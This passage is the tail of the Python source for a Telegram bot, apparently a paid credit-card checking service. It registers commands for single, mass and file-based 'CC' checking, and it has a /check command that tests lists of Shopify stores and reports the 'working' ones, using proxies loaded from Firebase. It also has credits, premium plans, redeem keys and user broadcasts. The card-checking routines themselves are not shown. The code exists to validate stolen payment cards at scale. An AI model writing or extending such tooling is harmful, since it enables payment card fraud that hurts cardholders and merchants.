            tested += 1
            if res[0]:
                working += 1
            else:
                dead += 1
            if progress_callback and (tested % 25 == 0 or tested == total):
                await progress_callback(tested, total, working, dead)
            return site_url, res

    for task in asyncio.as_completed([asyncio.create_task(_run(i, s)) for i, s in enumerate(sites)]):
        site_url, res = await task
        results[site_url] = res
    return results


async def create_sites_report(test_results: Dict[str, Tuple[bool, str, str]]) -> io.BytesIO:
    working_count = sum(1 for _, (ok, _, _) in test_results.items() if ok)
    lines = [f"Total working Sites - {working_count}", "═════════════════════════════"]
    for url, (ok, resp_text, price) in test_results.items():
        if ok:
            lines.append(f"{extract_domain_from_url(url)}  {{{resp_text}}}  {f'(${price})' if price else ''}")
    buf = io.BytesIO("\n".join(lines).encode('utf-8'))
    buf.name = "shopify_workingsites.txt"
    return buf


async def update_progress_message_site(context, chat_id, message_id, tested, total, working, dead):
    pct = int((tested / total) * 100) if total > 0 else 0
    try:
        await context.bot.edit_message_text(
            chat_id=chat_id,
            message_id=message_id,
            text=(
                f"<pre>⩙ 𝑺𝒕𝒂𝒕𝒖𝒔 ↬ 𝙋𝙧𝙤𝙘𝙚𝙨𝙨𝙞𝙣𝙜 📊</pre>\n"
                f"𝐓𝐨𝐭𝚊𝐥: <code>{total}</code> | 𝐓𝐞𝐬𝐭𝐞𝐝: <code>{tested}/{total} ({pct}%)</code>\n"
                f"✅ 𝐖𝐨𝐫𝐤𝐢𝐧𝐠: <code>{working}</code> | ❌ 𝐃𝐞𝐚𝐝: <code>{dead}</code>"
            ),
            parse_mode="HTML"
        )
    except Exception:
        pass


@force_join
@maintenance_check('check')
async def check_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    sites_to_test = []
    if update.message.document and update.message.document.mime_type == "text/plain":
        file = await context.bot.get_file(update.message.document.file_id)
        sites_to_test = extract_urls_from_text((await file.download_as_bytearray()).decode('utf-8', errors='ignore'))
    elif context.args:
        sites_to_test = extract_urls_from_text(" ".join(context.args))
    elif update.message.reply_to_message:
        r = update.message.reply_to_message
        if r.text:
            sites_to_test = extract_urls_from_text(r.text)
        elif r.document and r.document.mime_type == "text/plain":
            file = await context.bot.get_file(r.document.file_id)
            sites_to_test = extract_urls_from_text((await file.download_as_bytearray()).decode('utf-8', errors='ignore'))

    if not sites_to_test:
        await update.message.reply_text("Usage: /check https://site1.com https://site2.com or reply to a .txt file.")
        return

    status_message = await update.message.reply_text(f"Testing {len(sites_to_test)} sites...")

    async def progress_cb(tested, total, working, dead):
        await update_progress_message_site(context, update.message.chat_id, status_message.message_id, tested, total, working, dead)

    test_results = await test_sites_batch(sites_to_test, progress_cb)
    working_count = sum(1 for _, (ok, _, _) in test_results.items() if ok)
    report_file = await create_sites_report(test_results)
    await context.bot.send_document(
        chat_id=update.message.chat_id,
        document=report_file,
        caption=f"✅ Working: <code>{working_count}/{len(sites_to_test)}</code>",
        parse_mode="HTML"
    )
    try:
        await status_message.delete()
    except Exception:
        pass


def listen_firebase_config():
    try:
        def on_proxies_update(event):
            global HARDCODED_PROXIES
            HARDCODED_PROXIES = event.data if isinstance(event.data, list) else []

        def on_sites_update(event):
            global SITES
            SITES = event.data if isinstance(event.data, list) else []

        firebase_db.reference('/config/proxies').listen(on_proxies_update)
        firebase_db.reference('/config/sites').listen(on_sites_update)
    except Exception as e:
        logger.error(f"Error setting up Firebase listeners: {e}")


async def setup_bot_commands(application: Application):
    commands = [
        BotCommand("start", "Start the bot"),
        BotCommand("register", "Register your account"),
        BotCommand("claim", "Claim daily credits"),
        BotCommand("credits", "Check your credits"),
        BotCommand("cmds", "Show all commands"),
        BotCommand("hf", "Check single CC"),
        BotCommand("mhf", "Mass CC checking"),
        BotCommand("mtxt", "Check CC from file"),
        BotCommand("plans", "View premium plans"),
        BotCommand("info", "Your account info"),
        BotCommand("redeem", "Redeem a key"),
        BotCommand("stop", "Stop active check"),
        BotCommand("check", "Check sites"),
    ]
    await application.bot.set_my_commands(commands)


async def bot_error_handler(update: object, context: ContextTypes.DEFAULT_TYPE):
    logger.error(f"Update {update} caused error {context.error}")
    try:
        if isinstance(update, Update) and update.effective_message:
            await update.effective_message.reply_text("⚠️ An error occurred while processing your request.")
    except Exception:
        pass


_processing_keys = set()


def update_broadcast_status_sync(key: str, status: str, sent: int, failed: int, total: int, error: str = ""):
    try:
        payload = {
            'status': status,
            'sent': sent,
            'failed': failed,
            'total': total,
            'last_update': datetime.now(timezone.utc).isoformat()
        }
        if error:
            payload['error'] = error
        firebase_db.reference(f'/broadcasts/queue/{key}').update(payload)
    except Exception as e:
        logger.error(f"Error updating broadcast status: {e}")


async def process_broadcast_sync(key: str, data: dict, app):
    try:
        message = str(data.get('message', '')).strip()
        if not message:
            update_broadcast_status_sync(key, 'failed', 0, 0, 0, "Empty message")
            return

        users_data = firebase_db.reference('/users').get()
        if not isinstance(users_data, dict):
            update_broadcast_status_sync(key, 'failed', 0, 0, 0, "No users found")
            return

        user_ids = [int(k) for k, v in users_data.items() if str(k).isdigit() and isinstance(v, dict)]
        total = len(user_ids)
        update_broadcast_status_sync(key, 'processing', 0, 0, total)

        sent = failed = processed = 0
        lock = asyncio.Lock()
        sem = asyncio.Semaphore(25)

        async def send_one(uid):
            nonlocal sent, failed, processed
            async with sem:
                try:
                    await app.bot.send_message(chat_id=uid, text=message)
                    async with lock:
                        sent += 1
                except Exception:
                    async with lock:
                        failed += 1
                async with lock:
                    processed += 1
                    idx = processed
                if idx % 100 == 0 or idx == total:
                    update_broadcast_status_sync(key, 'processing', sent, failed, total)

        if user_ids:
            await asyncio.gather(*[asyncio.create_task(send_one(u)) for u in user_ids], return_exceptions=True)

        update_broadcast_status_sync(key, 'completed', sent, failed, total)
        firebase_db.reference('/broadcasts/latest').set({
            'message': message[:100], 'total': total, 'sent': sent,
            'failed': failed, 'timestamp': datetime.now(timezone.utc).isoformat()
        })
        firebase_db.reference(f'/broadcasts/queue/{key}').delete()
    except Exception as e:
        logger.error(f"process_broadcast_sync error: {e}")
        update_broadcast_status_sync(key, 'failed', 0, 0, 0, str(e)[:100])


async def listen_broadcast_queue(app):
    while True:
        try:
            ref = firebase_db.reference('/broadcasts/queue')
            data = ref.get()
            if isinstance(data, dict):
                for key, bdata in data.items():
                    if not isinstance(bdata, dict) or bdata.get('status') != 'pending' or key in _processing_keys:
                        continue
                    _processing_keys.add(key)
                    ref.child(key).update({'status': 'processing'})
                    try:
                        await process_broadcast_sync(key, bdata, app)
                    finally:
                        _processing_keys.discard(key)
        except Exception as e:
            logger.exception(f"Broadcast queue error: {e}")
        await asyncio.sleep(1)


def listen_broadcast_results():
    try:
        def on_update(event):
            if event.data:
                logger.info(f"📊 Broadcast results updated: {event.data}")
        firebase_db.reference('/broadcasts/latest').listen(on_update)
    except Exception as e:
        logger.error(f"Broadcast results listener error: {e}")


async def fix_old_users_online():
    try:
        users = firebase_db.reference('/users').get()
        if isinstance(users, dict):
            for uid in users.keys():
                firebase_db.reference(f'/users/{uid}').update({'registered': True})
            print(f"✅ All {len(users)} users fixed — registered: True set")
    except Exception as e:
        print(f"Error: {e}")


async def post_init(application: Application):
    await setup_bot_commands(application)
    await fix_old_users_online()
    asyncio.create_task(listen_broadcast_queue(application))
    listen_broadcast_results()
    print("✅ Bot initialized and broadcast system started!")


def main():
    load_config_from_firebase()
    listen_firebase_config()
    update_bot_online_status_sync(True)

    application = (
        Application.builder()
        .token(BOT_TOKEN)
        .concurrent_updates(True)
        .post_init(post_init)
        .build()
    )

    application.add_handler(CommandHandler("start", start))
    application.add_handler(CommandHandler("register", register))
    application.add_handler(CommandHandler("claim", claim))
    application.add_handler(CommandHandler("credits", credits))
    application.add_handler(CommandHandler("cmds", cmds))
    application.add_handler(CommandHandler("hf", hf))
    application.add_handler(CommandHandler("mhf", mhf))
    application.add_handler(CommandHandler("mtxt", mtxt_command))
    application.add_handler(CommandHandler("stop", stop_command))
    application.add_handler(CommandHandler("info", info))
    application.add_handler(CommandHandler("plans", plans))
    application.add_handler(CommandHandler("owner", owner))
    application.add_handler(CommandHandler("auth", auth))
    application.add_handler(CommandHandler("unauth", unauth))
    application.add_handler(CommandHandler("key", key))
    application.add_handler(CommandHandler("redeem", redeem))
    application.add_handler(CommandHandler("ban", ban))
    application.add_handler(CommandHandler("unban", unban))
    application.add_handler(CommandHandler("broadcast", broadcast))
    application.add_handler(CommandHandler("check", check_command))
    application.add_handler(CommandHandler("users", check_users))

    application.add_handler(CallbackQueryHandler(verify_join_callback, pattern="^verify_join$"))
    application.add_handler(CallbackQueryHandler(check_joined_callback, pattern="^check_joined$"))
    application.add_error_handler(bot_error_handler)

    print("🤖 Bot is starting...")
    print(f"📢 Channel: {CHANNEL_LINK}")
    print(f"👥 Group: {GROUP_LINK}")
    print(f"🌐 API URLs: {len(API_URLS)} loaded | Proxies: {len(HARDCODED_PROXIES)} | Sites: {len(SITES)}")

    try:
        application.run_polling(allowed_updates=Update.ALL_TYPES)
    except KeyboardInterrupt:
        print("🛑 Bot stopped by user")
    finally:
        update_bot_online_status_sync(False)


if __name__ == "__main__":
    main()